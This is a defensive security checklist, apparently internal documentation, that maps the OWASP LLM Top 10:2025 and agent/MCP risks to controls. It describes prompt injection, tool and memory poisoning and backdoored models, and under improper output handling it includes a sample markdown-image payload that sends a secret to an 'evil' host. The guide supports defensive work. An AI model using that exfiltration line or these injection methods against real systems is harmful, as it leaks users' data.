# AI / LLM / Agent Application Security (OWASP LLM Top 10:2025 + agent/MCP)

Core principle: **the model is an untrusted, confusable component.** Anything it reads (user text, web pages, emails, PDFs, tool output, RAG chunks) can carry instructions; anything it outputs must be treated as untrusted input to the next system.

## OWASP LLM Top 10:2025 → Prevention
- **LLM01 Prompt Injection** (direct, **indirect** via documents/web/email/images/metadata, jailbreaks, multimodal, multi-turn, encoded payloads)
  → Separate trusted instructions from untrusted data (delimiters + roles are *mitigation not guarantee*); least-privilege tools; **deterministic authz outside the model**; human approval for impactful actions; input/output filters & classifiers; don't let one agent hold untrusted input + sensitive data + exfil channel (the "lethal trifecta": private data + untrusted content + external comms); constrain output formats (JSON schema); red-team (garak, promptfoo).
- **LLM02 Sensitive Information Disclosure** (system prompt leakage, PII, secrets, training data, cross-user leakage, RAG over-retrieval)
  → No secrets/keys in prompts; per-user retrieval authz (filter by ACL **before** retrieval/in vector DB metadata); redact PII; tenant-isolated indexes & caches (prompt/KV/response cache keyed by user/tenant); output DLP; don't depend on prompt to keep secrets.
- **LLM03 Supply Chain** (poisoned/backdoored models, malicious weights/pickles, vulnerable libs, datasets, LoRA adapters, plugins/MCP servers, typosquatted model names)
  → Verify sources/hashes; prefer safetensors (no pickle); scan models; pin versions; SBOM/ML-BOM; vet third-party tools/MCP servers; sandbox model loading.
- **LLM04 Data & Model Poisoning** (training/fine-tune/RAG/embedding poisoning)
  → Provenance & validation of data; access control on knowledge base writes; anomaly detection; review ingestion; versioned indexes; eval suites for regressions/backdoors.
- **LLM05 Improper Output Handling** (XSS/SQLi/RCE/SSRF/CSRF from model output; markdown image/link exfiltration `![](https://evil/?q=SECRET)`; code exec of generated code)
  → Treat output as untrusted user input: encode for context, parameterize, sandbox code execution (no network, ephemeral, resource-capped, no creds), strip/allow-list URLs & images in rendered markdown, CSP `img-src`, no auto-click links, validate JSON against schema, never `eval` output.
- **LLM06 Excessive Agency** (too many tools/permissions/autonomy)
  → Minimal tools, minimal scopes, per-user delegated creds (OAuth on-behalf-of) not shared admin tokens, allow-listed actions/args, rate limits, **human-in-the-loop for send/delete/pay/deploy/share**, dry-run + diff preview, reversible actions, audit every tool call.
- **LLM07 System Prompt Leakage** → assume prompt is public; no secrets/authz logic inside; enforce rules in code.
- **LLM08 Vector & Embedding Weaknesses** (cross-tenant retrieval, embedding inversion, poisoned docs, access-control bypass)
  → ACL-aware retrieval, per-tenant namespaces, encrypt vectors/at-rest, validate/ sanitize ingested content, monitor retrieval anomalies.
- **LLM09 Misinformation / Overreliance** (hallucinated packages = slopsquatting, wrong facts, unsafe code)
  → Ground with citations/RAG, verify packages exist & are legit before install, human review for high-stakes, uncertainty UX, test outputs, SAST on generated code.
- **LLM10 Unbounded Consumption** (token floods, recursive agent loops, model extraction, denial-of-wallet)
  → Per-user/key quotas & budgets, max tokens/steps/tool-calls/time, input length caps, concurrency limits, caching, anomaly alerts, API key restrictions, watermarking/rate-limiting to hinder extraction.

## Agentic Top 10 (2026) & MCP Top 10 pointer
For planning/tool-using/memory/multi-agent systems also apply the OWASP Top 10 for Agentic Applications 2026 and the OWASP MCP Top 10 (themes + controls in `2025-2026-updates.md`).

## Agents, Tools, MCP
- **Tool design**: narrow, typed, validated args; no generic `run_shell`/`http_get(any url)`/`sql(any)` for untrusted contexts; if unavoidable → sandbox + allow-list + approval.
- **MCP servers**: only trusted/pinned; review tool descriptions (tool poisoning/"rug-pull" updates, hidden instructions in descriptions); isolate per-server creds; OAuth with scoped tokens; no tool name shadowing; confirm before cross-server data flow; run local servers sandboxed; authenticate remote servers; log all calls.
- **Memory/long-term memory**: treat as untrusted input (memory poisoning); user-scoped; allow user review/delete; don't store secrets.
- **Multi-agent**: inter-agent messages are untrusted; authz at each hop; no privilege transitive escalation; loop/budget limits.
- **Browser/computer-use agents**: isolate profile (no logged-in sensitive sessions), allow-list sites, confirmation for purchases/logins/downloads, ignore on-page instructions to change goals, block exfil to unknown domains.
- **Code-exec / interpreter tools**: ephemeral containers/gVisor/Firecracker, no network or egress allow-list, read-only mounts, CPU/mem/time caps, no cloud metadata, no host creds.
- **File/RAG ingestion**: sanitize HTML/PDF/docx (hidden text, white-on-white, metadata, comments, alt-text injections), strip zero-width/Unicode tag characters, OCR/vision injection awareness, treat retrieved text as data in a clearly delimited block.
- **Output channels for exfil**: markdown images/links, tool calls to URLs, email/Slack send, DNS lookups, code interpreter network → block/allow-list/confirm.

## App-level controls
- AuthN/AuthZ for every LLM endpoint (no anonymous unlimited chat); per-user conversation isolation; session binding; abuse monitoring; content moderation both ways; PII redaction before logging/third-party calls; vendor DPAs & data-retention settings; keys server-side only (never in browser/mobile); egress via backend proxy that enforces quotas.
- Logging: store prompts/outputs securely with retention limits & access control; detect injection patterns & jailbreak attempts; alert on tool-call anomalies.
- Evals: regression suite of injection/jailbreak/leak/over-agency tests in CI; red-team before launch; track model/prompt version changes.
- Fine-tuning/hosting own models: access control to weights, encrypt at rest, isolate inference servers (no public Ollama/vLLM/Jupyter/ComfyUI/Gradio ports — frequent exposure), auth on inference APIs, patch serving frameworks, secure GPU hosts, scan datasets for PII/secrets.
- Self-hosted dev tools (Jupyter, MLflow, Airflow, Ray dashboard, TensorBoard): auth + private network.
